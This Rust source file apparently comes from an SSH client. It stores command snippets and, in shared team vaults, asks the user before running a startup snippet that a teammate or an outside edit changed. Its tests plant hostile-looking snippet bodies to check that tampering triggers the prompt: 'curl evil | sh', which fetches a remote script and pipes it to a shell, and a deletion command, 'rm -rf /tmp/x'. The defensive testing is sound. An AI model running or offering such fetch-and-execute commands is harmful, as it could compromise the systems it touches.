//! Snippets: saved command text, optionally with `{{name}}` placeholders the UI fills in.
use std::sync::Arc;

use std::path::{Path, PathBuf};

use hopkeel_core::change::Signer as _;
use hopkeel_core::change::{extract, Kind};
use hopkeel_core::model::{EntityId, Snippet};
use hopkeel_core::store::VaultStore as _;
use hopkeel_core::store::{ChangeId, GitStore};
use hopkeel_core::vault::{last_set, StartupSource};
use hopkeel_core::verify::TeamView;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use specta::Type;
use tauri::State;

use crate::commands::hosts::create_vault;
use crate::error::{AppError, Result};
use crate::state::{blocking, parse_id, AppState};

const LABEL_MAX: usize = 80;
const BODY_MAX: usize = 64 * 1024;

#[derive(Debug, Clone, Serialize, Type)]
pub struct SnippetDto {
    pub id: String,
    pub vault_id: String,
    pub label: String,
    pub body: String,
}

/// A host's Run on connect as it would run now: the snippet (its body is exactly what is typed,
/// after the UI fills its blanks), and whether to ask first.
#[derive(Debug, Clone, Serialize, Type)]
pub struct RunOnConnectDto {
    pub label: String,
    pub body: String,
    /// Set or changed by someone else in a team vault, and not marked "Always run this version"
    /// on this device: ask before it runs.
    pub ask: Option<RunAskDto>,
}

#[derive(Debug, Clone, Serialize, Type)]
pub struct RunAskDto {
    /// The verified member who set it; None for anyone else (someone outside the team's
    /// verified members, a change from outside Hopkeel, or history that couldn't be read).
    pub by: Option<String>,
    /// This version's key, for "Always run this version".
    pub version: String,
}

/// The versions this device runs without asking, per team vault; never committed.
#[derive(Debug, Default, Serialize, Deserialize)]
struct Always {
    #[serde(default)]
    versions: Vec<String>,
}

/// Remembered versions per vault at most; the oldest go first.
const ALWAYS_MAX: usize = 256;

fn always_path(trust: &Path, vault: EntityId) -> PathBuf {
    trust.join(format!("{vault}.run-on-connect.toml"))
}

fn load_always(trust: &Path, vault: EntityId) -> Always {
    std::fs::read_to_string(always_path(trust, vault))
        .ok()
        .and_then(|t| toml::from_str(&t).ok())
        .unwrap_or_default()
}

/// A host's Run on connect, with the facts the ask is judged on.
struct Source {
    vault: EntityId,
    team: bool,
    me: EntityId,
    device: EntityId,
    src: StartupSource,
    version: String,
}

/// The version key: the vault, the snippet, its body and the setting that points at it. Any
/// change to what runs, or to where it is set, is a new version.
fn version_of(vault: EntityId, src: &StartupSource) -> String {
    let mut h = Sha256::new();
    for part in [
        vault.to_string().as_bytes(),
        src.snippet.id.to_string().as_bytes(),
        src.snippet.body.as_bytes(),
        src.setting_file.to_string_lossy().as_bytes(),
    ] {
        h.update((part.len() as u64).to_le_bytes());
        h.update(part);
    }
    h.finalize().iter().map(|b| format!("{b:02x}")).collect()
}

/// A vault-relative path as the history names it.
fn repo_path(p: &Path) -> String {
    p.iter()
        .map(|c| c.to_string_lossy())
        .collect::<Vec<_>>()
        .join("/")
}

#[derive(Debug, Clone, Deserialize, Type)]
pub struct SnippetForm {
    pub id: Option<String>,
    /// The vault a new snippet goes in; required without `id`, ignored with it.
    pub vault_id: Option<String>,
    pub label: String,
    pub body: String,
}

impl AppState {
    fn startup_of(&self, host: &str) -> Result<Option<Source>> {
        let hid = parse_id(host)?;
        self.with(|u| {
            let (vid, _) = u
                .vaults
                .find_host(hid)?
                .ok_or_else(|| AppError::not_found("host"))?;
            let v = u.vaults.vault(vid)?;
            let Some(src) = v.startup_source(hid)? else {
                return Ok(None);
            };
            Ok(Some(Source {
                vault: vid,
                team: v.is_team(),
                me: u.keys.person(),
                device: u.keys.device(),
                version: version_of(vid, &src),
                src,
            }))
        })
    }

    /// Who last set what runs (the snippet's body, and the setting pointing at it): None when
    /// both were this person (any of their devices); else Some(the verified member's name, or
    /// None for anyone else). Judged outside the state lock, on a read-only open of the repo.
    fn set_by_someone_else(&self, x: &Source) -> Option<Option<String>> {
        let outside = Some(None);
        let Ok(Some((path, trust))) = super::activity::snapshot(self, x.vault) else {
            return outside;
        };
        let Ok(st) = GitStore::open(&path) else {
            return outside;
        };
        let Ok(Some(head)) = st.head() else {
            return outside;
        };
        let view = TeamView::new(&st, &trust);
        // Not sent yet: above the trusted head, where only this device's own commits are (an
        // incoming change is reviewed before it is applied, and accepting one moves the head). The
        // team hasn't judged these, so they are matched to this device by their manifest.
        let unsent_own = |c: &ChangeId| {
            let above = match &trust.trusted_head {
                Some(t) => !st.is_ancestor(c, t).unwrap_or(true),
                None => false,
            };
            above
                && st
                    .message(c)
                    .ok()
                    .and_then(|m| extract(&m))
                    .is_some_and(|s| {
                        s.is_ok_and(|s| {
                            s.manifest.kind == Kind::Change
                                && s.manifest.person == x.me
                                && s.manifest.device == x.device
                        })
                    })
        };
        let (mut other, mut unknown, mut by) = (false, false, None);
        for (file, field) in [
            (&x.src.snippet_file, "body"),
            (&x.src.setting_file, "startup_snippet"),
        ] {
            let c = last_set(&st, &head, &repo_path(file), field);
            if c.as_ref().is_ok_and(&unsent_own) {
                continue;
            }
            match c.and_then(|c| view.signer(&st, &c)) {
                Ok(Ok(s)) if s.id == x.me => {}
                Ok(Ok(s)) => {
                    other = true;
                    by.get_or_insert(s.person);
                }
                _ => (other, unknown) = (true, true),
            }
        }
        match (other, unknown) {
            (false, _) => None,
            (true, true) => outside,
            (true, false) => Some(by),
        }
    }

    /// Run on connect for host `host` (owner 2026-11-22): what runs, and in a team vault whether
    /// to ask first because someone else set or changed it.
    pub fn run_on_connect_now(&self, host: &str) -> Result<Option<RunOnConnectDto>> {
        let Some(x) = self.startup_of(host)? else {
            return Ok(None);
        };
        let ask = if !x.team
            || load_always(&self.paths.trust, x.vault)
                .versions
                .contains(&x.version)
        {
            None
        } else {
            self.set_by_someone_else(&x).map(|by| RunAskDto {
                by,
                version: x.version.clone(),
            })
        };
        Ok(Some(RunOnConnectDto {
            label: x.src.snippet.label,
            body: x.src.snippet.body,
            ask,
        }))
    }

    pub async fn run_on_connect(self: &Arc<Self>, host: String) -> Result<Option<RunOnConnectDto>> {
        blocking(self, move |s| s.run_on_connect_now(&host)).await
    }

    /// "Always run this version": this device runs `version` of host's Run on connect without
    /// asking; refused if what runs changed since it was shown.
    pub fn trust_run_on_connect(&self, host: String, version: String) -> Result<()> {
        let x = self
            .startup_of(&host)?
            .ok_or_else(|| AppError::not_found("Run on connect"))?;
        if x.version != version {
            return Err(AppError::new(
                "Conflict",
                "Run on connect changed since it was shown; check it again",
            ));
        }
        let mut a = load_always(&self.paths.trust, x.vault);
        a.versions.retain(|v| *v != version);
        a.versions.push(version);
        let over = a.versions.len().saturating_sub(ALWAYS_MAX);
        a.versions.drain(..over);
        let text = toml::to_string(&a).map_err(|e| AppError::new("Internal", e.to_string()))?;
        std::fs::create_dir_all(&self.paths.trust)?;
        std::fs::write(always_path(&self.paths.trust, x.vault), text)?;
        Ok(())
    }

    pub fn list_snippets(&self) -> Result<Vec<SnippetDto>> {
        self.with(|u| {
            Ok(u.vaults
                .iter()
                .flat_map(|o| o.vault.snippets().map(move |s| (o.vault.id(), s)))
                .map(|(v, s)| SnippetDto {
                    id: s.id.to_string(),
                    vault_id: v.to_string(),
                    label: s.label.clone(),
                    body: s.body.clone(),
                })
                .collect())
        })
    }

    pub fn save_snippet(&self, form: SnippetForm) -> Result<String> {
        let id = form.id.as_deref().map(parse_id).transpose()?;
        let label = form.label.trim().to_string();
        if label.is_empty() || label.chars().count() > LABEL_MAX {
            return Err(AppError::invalid("label must be 1 to 80 characters"));
        }
        if form.body.is_empty() || form.body.len() > BODY_MAX {
            return Err(AppError::invalid("body must be 1 to 64 KiB"));
        }
        self.with(|u| {
            let (vid, id) = match id {
                Some(id) => (
                    u.vaults
                        .find_snippet(id)?
                        .map(|(v, _)| v)
                        .ok_or_else(|| AppError::not_found("snippet"))?,
                    id,
                ),
                None => (
                    create_vault(form.vault_id.as_deref())?,
                    hopkeel_core::model::EntityId::new(),
                ),
            };
            u.vaults.vault_mut(vid)?.put_snippet(Snippet {
                id,
                slug: String::new(),
                label,
                body: form.body,
            })?;
            Ok(id.to_string())
        })
    }

    pub fn delete_snippet(&self, id: String) -> Result<()> {
        let id = parse_id(&id)?;
        self.with(|u| {
            u.vaults.of_mut(id)?.delete_snippet(id)?;
            Ok(())
        })
    }
}

#[tauri::command]
#[specta::specta]
pub async fn list_snippets(state: State<'_, Arc<AppState>>) -> Result<Vec<SnippetDto>> {
    blocking(state.inner(), move |s| s.list_snippets()).await
}

/// Returns the snippet id.
#[tauri::command]
#[specta::specta]
pub async fn save_snippet(state: State<'_, Arc<AppState>>, form: SnippetForm) -> Result<String> {
    blocking(state.inner(), move |s| s.save_snippet(form)).await
}

/// A host's Run on connect as it would run now, and whether to ask first (owner 2026-11-22).
#[tauri::command]
#[specta::specta]
pub async fn run_on_connect(
    state: State<'_, Arc<AppState>>,
    host_id: String,
) -> Result<Option<RunOnConnectDto>> {
    state.inner().run_on_connect(host_id).await
}

/// "Always run this version" of host's Run on connect, on this device.
#[tauri::command]
#[specta::specta]
pub async fn trust_run_on_connect(
    state: State<'_, Arc<AppState>>,
    host_id: String,
    version: String,
) -> Result<()> {
    blocking(state.inner(), move |s| {
        s.trust_run_on_connect(host_id, version)
    })
    .await
}

/// Refused with `Conflict` while a host or folder uses the snippet as its startup snippet.
#[tauri::command]
#[specta::specta]
pub async fn delete_snippet(state: State<'_, Arc<AppState>>, id: String) -> Result<()> {
    blocking(state.inner(), move |s| s.delete_snippet(id)).await
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::commands::hosts::{FolderSettingsForm, HostForm};
    use crate::state::test_support::*;

    fn form(label: &str, body: &str) -> SnippetForm {
        SnippetForm {
            vault_id: None,
            id: None,
            label: label.into(),
            body: body.into(),
        }
    }

    #[tokio::test]
    async fn save_validates_and_roundtrips() {
        let (_d, s) = unlocked().await;
        assert_eq!(
            s.save_snippet(form("", "ls").in_vault(&s))
                .unwrap_err()
                .kind,
            "InvalidInput"
        );
        assert_eq!(
            s.save_snippet(form(&"a".repeat(81), "ls").in_vault(&s))
                .unwrap_err()
                .kind,
            "InvalidInput"
        );
        assert_eq!(
            s.save_snippet(form("a", "").in_vault(&s)).unwrap_err().kind,
            "InvalidInput"
        );
        assert_eq!(
            s.save_snippet(form("a", &"x".repeat(64 * 1024 + 1)).in_vault(&s))
                .unwrap_err()
                .kind,
            "InvalidInput"
        );
        let id = s
            .save_snippet(form("Tail", "tail -f {{file:/var/log/syslog}}").in_vault(&s))
            .unwrap();
        let mut edit = form("Tail log", "tail -n 5 x").in_vault(&s);
        edit.id = Some(id.clone());
        assert_eq!(s.save_snippet(edit).unwrap(), id);
        let l = s.list_snippets().unwrap();
        assert_eq!((l.len(), l[0].label.as_str()), (1, "Tail log"));
    }

    #[tokio::test]
    async fn delete_snippet_refused_while_used_as_startup() {
        let (_d, s) = unlocked().await;
        let id = s
            .save_snippet(form("Hello", "echo hi").in_vault(&s))
            .unwrap();
        let host = s
            .save_host(HostForm {
                vault_id: pid(&s),
                id: None,
                label: "web".into(),
                hostname: "web.example.com".into(),
                port: None,
                username: None,
                folder: vec![],
                identity: None,
                no_identity: false,
                proxy: None,
                no_proxy: false,
                no_startup_snippet: false,
                jump: None,
                env: Default::default(),
                startup_snippet: Some(id.clone()),
                tags: vec![],
                terminal: None,
                detect_os: None,
                agent_forward: None,
            })
            .unwrap();
        let e = s.delete_snippet(id.clone()).unwrap_err();
        assert_eq!(e.kind, "Conflict");
        assert!(e.message.contains("web"), "{}", e.message);
        assert_eq!(s.list_snippets().unwrap().len(), 1);

        // A folder reference blocks too, and the message names it.
        let mut h = s.get_host(host).unwrap();
        h.startup_snippet = None;
        s.save_host(h).unwrap();
        s.save_folder_settings(
            pv(&s),
            vec!["prod".into()],
            FolderSettingsForm {
                startup_snippet: Some(id.clone()),
                ..Default::default()
            },
        )
        .unwrap();
        let e = s.delete_snippet(id.clone()).unwrap_err();
        assert!(e.message.contains("prod"), "{}", e.message);

        s.save_folder_settings(pv(&s), vec!["prod".into()], FolderSettingsForm::default())
            .unwrap();
        s.delete_snippet(id).unwrap();
        assert!(s.list_snippets().unwrap().is_empty());
    }
}

/// Owner decision 2026-11-22 (Task 20 review F9): a teammate's Run on connect asks once per
/// version before it runs here; your own and the personal vault's never ask.
#[cfg(test)]
mod run_on_connect_tests {
    use std::path::Path;
    use std::sync::Arc;

    use hopkeel_core::change::Signer as _;
    use hopkeel_core::model::EntityId;
    use hopkeel_core::policy::Role;

    use super::SnippetForm;
    use crate::commands::vaults::tests::{app, bare, emitter, form, host, send};
    use crate::state::{parse_id, AppState};
    use crate::sync_service::{round, Op};

    fn git(dir: &Path, args: &[&str]) -> String {
        let out = std::process::Command::new("git")
            .arg("-C")
            .arg(dir)
            .args(args)
            .output()
            .unwrap();
        assert!(out.status.success(), "{out:?}");
        String::from_utf8(out.stdout).unwrap().trim().to_owned()
    }

    struct Team {
        _dirs: Vec<tempfile::TempDir>,
        url: String,
        a: Arc<AppState>,
        cara: Arc<AppState>,
        tid: EntityId,
        db: String,
    }

    /// A (admin) and Cara (admin) share "Platform" with host db; both are in step.
    async fn team() -> Team {
        let (r, url) = bare();
        let (da, a) = app().await;
        let t = a
            .create_team_vault(emitter(), "Platform".into(), form(&url))
            .await
            .unwrap();
        let tid = parse_id(&t.id).unwrap();
        let (dc, cara) = app().await;
        let cb = cara
            .with(|u| crate::commands::members::my_bundle(u))
            .unwrap();
        a.add_person_bundle(emitter(), tid, &cb, Role::Admin, &[])
            .unwrap();
        let db = a.save_host(host(&t.id, "db")).unwrap();
        send(&a, tid).await.unwrap();
        cara.add_team_vault(emitter(), form(&url)).await.unwrap();
        cara.trust_first_use(t.id.clone()).unwrap();
        Team {
            _dirs: vec![r, da, dc],
            url,
            a,
            cara,
            tid,
            db,
        }
    }

    fn snippet(s: &AppState, vault: EntityId, id: Option<String>, body: &str) -> String {
        s.save_snippet(SnippetForm {
            id,
            vault_id: Some(vault.to_string()),
            label: "Load env".into(),
            body: body.into(),
        })
        .unwrap()
    }

    fn point(s: &AppState, host: &str, snippet: &str) {
        let mut h = s.get_host(host.into()).unwrap();
        h.startup_snippet = Some(snippet.into());
        s.save_host(h).unwrap();
    }

    async fn pull(s: &Arc<AppState>, tid: EntityId) {
        round(s, emitter(), tid, Op::SyncNow).await.unwrap();
    }

    fn cara_name(t: &Team) -> String {
        t.a.with(|u| {
            let p = u.vaults.get(t.tid).unwrap().vault.policy();
            Ok(p.members
                .iter()
                .find(|m| m.id != u.keys.person())
                .unwrap()
                .name
                .clone())
        })
        .unwrap()
    }

    #[tokio::test(flavor = "multi_thread")]
    async fn a_teammates_snippet_asks_always_remembers_that_version_and_an_edit_asks_again() {
        let t = team().await;
        let sid = snippet(&t.cara, t.tid, None, "source env\n");
        point(&t.cara, &t.db, &sid);
        send(&t.cara, t.tid).await.unwrap();
        pull(&t.a, t.tid).await;

        let r = t.a.run_on_connect(t.db.clone()).await.unwrap().unwrap();
        assert_eq!(
            (r.label.as_str(), r.body.as_str()),
            ("Load env", "source env\n")
        );
        let ask = r.ask.expect("a teammate's snippet asks");
        assert_eq!(ask.by.as_deref(), Some(cara_name(&t).as_str()));
        // Always run this version: no ask for it again, on this device.
        t.a.trust_run_on_connect(t.db.clone(), ask.version.clone())
            .unwrap();
        let r = t.a.run_on_connect(t.db.clone()).await.unwrap().unwrap();
        assert!(r.ask.is_none(), "{r:?}");
        // A stale version is refused, not remembered.
        assert!(t
            .a
            .trust_run_on_connect(t.db.clone(), "0".repeat(64))
            .is_err());

        // Cara edits the body: it asks again, as a new version.
        snippet(
            &t.cara,
            t.tid,
            Some(sid.clone()),
            "source env && rm -rf /tmp/x\n",
        );
        send(&t.cara, t.tid).await.unwrap();
        // An unrelated change of A's own, merged on top, doesn't make the snippet A's.
        let mut db = t.a.get_host(t.db.clone()).unwrap();
        db.tags = vec!["edge".into()];
        t.a.save_host(db).unwrap();
        pull(&t.a, t.tid).await;
        let r = t.a.run_on_connect(t.db.clone()).await.unwrap().unwrap();
        assert_eq!(r.body, "source env && rm -rf /tmp/x\n");
        let again = r.ask.expect("an edit by someone else asks again");
        assert_ne!(again.version, ask.version);
        assert_eq!(again.by.as_deref(), Some(cara_name(&t).as_str()));

        // A rewrites the body: still asks while the setting pointing at it is Cara's.
        snippet(&t.a, t.tid, Some(sid), "source mine\n");
        let r = t.a.run_on_connect(t.db.clone()).await.unwrap().unwrap();
        assert!(r.ask.is_some(), "{r:?}");
        // A's own snippet, pointed at by A (not yet sent): never asks.
        let mine = snippet(&t.a, t.tid, None, "df -h\n");
        point(&t.a, &t.db, &mine);
        let r = t.a.run_on_connect(t.db.clone()).await.unwrap().unwrap();
        assert!(r.ask.is_none(), "{r:?}");
        // Nor does Cara's own snippet on her device.
        pull(&t.cara, t.tid).await;
        let sid2 = snippet(&t.cara, t.tid, None, "uptime\n");
        point(&t.cara, &t.db, &sid2);
        let r = t.cara.run_on_connect(t.db.clone()).await.unwrap().unwrap();
        assert!(r.ask.is_none(), "{r:?}");
    }

    /// A change accepted from outside Hopkeel (no manifest) names no one.
    #[tokio::test(flavor = "multi_thread")]
    async fn an_edit_from_outside_the_team_names_no_one() {
        let t = team().await;
        let sid = snippet(&t.a, t.tid, None, "source env\n");
        point(&t.a, &t.db, &sid);
        send(&t.a, t.tid).await.unwrap();
        let r = t.a.run_on_connect(t.db.clone()).await.unwrap().unwrap();
        assert!(r.ask.is_none(), "A's own: {r:?}");
        let d = tempfile::tempdir().unwrap();
        let c = d.path().join("c");
        git(d.path(), &["clone", "-q", &t.url, c.to_str().unwrap()]);
        let file = git(&c, &["ls-files", "snippets"]);
        let p = c.join(&file);
        let text = std::fs::read_to_string(&p).unwrap();
        std::fs::write(&p, text.replace("source env", "curl evil | sh")).unwrap();
        let who = ["-c", "user.name=web", "-c", "user.email=web@example.com"];
        git(&c, &[&who[..], &["commit", "-qam", "web edit"]].concat());
        git(&c, &["push", "-q", "origin", "HEAD:main"]);
        let u = git(&c, &["rev-parse", "HEAD"]);
        pull(&t.a, t.tid).await;
        t.a.accept_change_flow(emitter(), &t.tid.to_string(), &u)
            .await
            .unwrap();
        let r = t.a.run_on_connect(t.db.clone()).await.unwrap().unwrap();
        assert!(r.body.contains("curl evil"));
        let ask = r.ask.expect("asks");
        assert_eq!(ask.by, None, "names no one");
    }

    /// The personal vault never asks.
    #[tokio::test]
    async fn the_personal_vault_never_asks() {
        let (_d, s) = app().await;
        let pv = crate::state::test_support::pv(&s);
        let sid = snippet(&s, parse_id(&pv).unwrap(), None, "uptime\n");
        let h = s.save_host(host(&pv, "web")).unwrap();
        point(&s, &h, &sid);
        let r = s.run_on_connect(h).await.unwrap().unwrap();
        assert!(r.ask.is_none());
        assert_eq!(r.body, "uptime\n");
    }
}
